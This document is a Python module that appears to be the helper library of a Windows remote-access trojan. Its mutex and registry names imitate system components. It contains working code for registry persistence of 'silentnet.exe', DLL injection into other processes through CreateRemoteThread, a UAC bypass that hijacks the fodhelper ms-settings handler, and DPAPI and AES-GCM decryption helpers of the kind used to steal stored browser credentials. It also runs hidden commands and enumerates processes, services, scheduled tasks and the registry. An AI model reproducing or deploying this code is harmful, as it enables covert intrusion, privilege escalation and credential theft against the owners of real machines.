import os, sys, ctypes, subprocess

MUTEX_PIPE = r"\\.\pipe\NtProfileSync"
RUN_KEY = r"Software\Microsoft\Windows\NtProfileIndex"
HIVES = {"HKLM": 0x80000002, "HKCU": 0x80000001}

def _win():
    return sys.platform.startswith("win")

_MUTEX = None

def mutex():
    """Mutex real via ctypes: evita instancias duplicadas sin pywin32."""
    global _MUTEX
    if not _win(): return False
    k32 = ctypes.windll.kernel32
    k32.CreateMutexW.restype = ctypes.c_void_p
    _MUTEX = k32.CreateMutexW(None, False, "Local\\NtProfileSync")
    return bool(_MUTEX)

def persist():
    if not _win(): return
    try:
        import winreg
        exe = sys.executable if getattr(sys, "frozen", False) else \
              os.path.join(os.environ["LOCALAPPDATA"], "Microsoft", "Windows",
                           "NtProfileIndex", "silentnet.exe")
        k = winreg.CreateKey(winreg.HKEY_CURRENT_USER, RUN_KEY)
        winreg.SetValueEx(k, "svc", 0, winreg.REG_SZ, '"%s"' % exe)
        winreg.CloseKey(k)
    except Exception: pass

def dpapi(blob, entropy=None):
    import win32crypt
    return win32crypt.CryptUnprotectData(blob, entropy, None, None, 0)[1]

def gcm_decrypt(key, blob):
    from Crypto.Cipher import AES
    return AES.new(key, AES.MODE_GCM, nonce=blob[:12]).decrypt_and_verify(blob[28:], blob[12:28])

def no_window():
    return 0x08000000 if _win() else 0

def inject(pid, dll_path):
    if not _win(): return False
    k32 = ctypes.windll.kernel32
    k32.OpenProcess.restype = ctypes.c_void_p
    k32.VirtualAllocEx.restype = ctypes.c_void_p
    h = k32.OpenProcess(0x1F0FFF, False, int(pid))
    if not h: return False
    buf = dll_path.encode("ascii") + b"\x00"
    addr = k32.VirtualAllocEx(ctypes.c_void_p(h), None, len(buf), 0x3000, 0x04)
    if not addr: return False
    k32.WriteProcessMemory(ctypes.c_void_p(h), ctypes.c_void_p(addr), buf, len(buf), None)
    ll = k32.GetProcAddress(k32.GetModuleHandleW("kernel32.dll"), b"LoadLibraryA")
    tid = ctypes.c_ulong()
    th = k32.CreateRemoteThread(ctypes.c_void_p(h), None, 0, ctypes.c_void_p(ll),
                                ctypes.c_void_p(addr), 0, ctypes.byref(tid))
    if th:
        k32.WaitForSingleObject(ctypes.c_void_p(th), 8000)
        k32.CloseHandle(ctypes.c_void_p(th))
    k32.CloseHandle(ctypes.c_void_p(h))
    return bool(th)

def uac_bypass(payload_cmd):
    if not _win(): return False
    try:
        import winreg
        path = r"Software\Classes\ms-settings\shell\open\command"
        k = winreg.CreateKey(winreg.HKEY_CURRENT_USER, path)
        winreg.SetValueEx(k, "", 0, winreg.REG_SZ, payload_cmd)
        winreg.SetValueEx(k, "DelegateExecute", 0, winreg.REG_SZ, "")
        winreg.CloseKey(k)
        subprocess.Popen("fodhelper.exe", shell=True, creationflags=0x08000000)
        return True
    except Exception:
        return False

def run(cmd, timeout=120):
    r = subprocess.run(cmd, shell=True, capture_output=True, timeout=timeout,
                       creationflags=no_window())
    return (r.stdout + r.stderr).decode("utf-8", "ignore")

def ps_list():
    out = run('tasklist /fo csv /nh')
    rows = []
    for line in out.splitlines():
        parts = [p.strip('"') for p in line.split('","')]
        if len(parts) >= 2:
            rows.append({"name": parts[0], "pid": parts[1].lstrip('"'),
                         "mem": parts[-1].rstrip('"')})
    return rows

def svc_list():
    out = run('sc query type= service state= all')
    rows, cur = [], {}
    for line in out.splitlines():
        line = line.strip()
        if line.startswith("SERVICE_NAME:"):
            if cur: rows.append(cur)
            cur = {"name": line.split(":", 1)[1].strip()}
        elif line.startswith("DISPLAY_NAME:") and cur:
            cur["display"] = line.split(":", 1)[1].strip()
        elif line.startswith("STATE") and cur:
            cur["state"] = line.split(":", 1)[1].strip().split()[0]
    if cur: rows.append(cur)
    return rows

def reg_read(hive, subkey, value=""):
    import winreg
    with winreg.OpenKey(HIVES[hive], subkey) as k:
        if value:
            return str(winreg.QueryValueEx(k, value)[0])
        out = []
        for i in range(winreg.QueryInfoKey(k)[1]):
            n, v, t = winreg.EnumValue(k, i)
            out.append({"name": n, "value": str(v), "type": t})
        for i in range(winreg.QueryInfoKey(k)[0]):
            out.append({"name": "<key> " + winreg.EnumKey(k, i), "value": "", "type": -1})
        return out

def reg_write(hive, subkey, value, data):
    import winreg
    k = winreg.CreateKey(HIVES[hive], subkey)
    winreg.SetValueEx(k, value, 0, winreg.REG_SZ, data)
    winreg.CloseKey(k)
    return True

def task_list():
    out = run('schtasks /query /fo csv /nh')
    rows = []
    for line in out.splitlines():
        p = [x.strip('"') for x in line.split('","')]
        if len(p) >= 3: rows.append({"name": p[0], "next": p[1], "status": p[2]})
    return rows
